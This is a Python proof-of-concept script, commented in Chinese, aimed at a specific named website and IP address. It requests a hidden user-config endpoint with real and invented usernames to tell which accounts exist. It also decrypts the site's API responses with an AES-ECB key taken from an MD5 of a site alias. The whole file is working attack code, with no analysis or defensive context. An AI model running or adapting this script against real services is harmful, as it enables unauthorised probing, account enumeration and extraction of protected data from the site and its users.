#!/usr/bin/env python3
# 用法: python3 poc.py <BASE> <ALIAS_B64> [IP]
# 例:   python3 poc.py https://bmw9899.com Ym13OTk5 8.216.58.205
import sys,re,base64,hashlib,subprocess
from Crypto.Cipher import AES
base=sys.argv[1].rstrip('/'); alias=sys.argv[2]
ip=sys.argv[3] if len(sys.argv)>3 else None
host=re.sub(r'^https?://','',base).split(':')[0]
def curl(p):
    c=['curl','-s','--noproxy','*','--max-time','20',
       '-H','Host: '+host,'-H','User-Agent: Mozilla/5.0']
    if ip: c+=['--resolve','%s:443:%s'%(host,ip)]
    return subprocess.run(c+[base+p],capture_output=True).stdout
def dec(body):
    t=re.search(rb'"data"\s*:\s*"([^"]+)"',body)
    t=(t.group(1) if t else body).strip()
    d=base64.b64decode(t+b'='*(-len(t)%4))
    try:
        d2=base64.b64decode(d+b'='*(-len(d)%4))
        if d2 and len(d2)%16==0: d=d2
    except Exception: pass
    k=hashlib.md5(alias.encode()).hexdigest().encode()
    o=AES.new(k,AES.MODE_ECB).decrypt(d[:len(d)//16*16])
    import re as _r
    return _r.sub(rb'[\x01-\x08]+$',b'',o).decode('utf8','replace')
# 1) 基线（应为 65B，alias/site/code/host 全不变）
print('[base ]',len(curl('/__bmw/user-cfg')),'bytes')
# 2) 真入参 u
for u in ('bmw999','zzqnotexist777'):
    r=curl('/__bmw/user-cfg?u='+u); print('[u=%s]'%u,len(r),r[:200].decode('utf8','replace'))
# 3) 解 entrance/api（无参应报 111034701，有参语言包应解出 JSON）
print('[ent  ]',dec(curl('/entrance/api'))[:200])
print('[ent_u]',dec(curl('/entrance/api?u=bmw999'))[:200])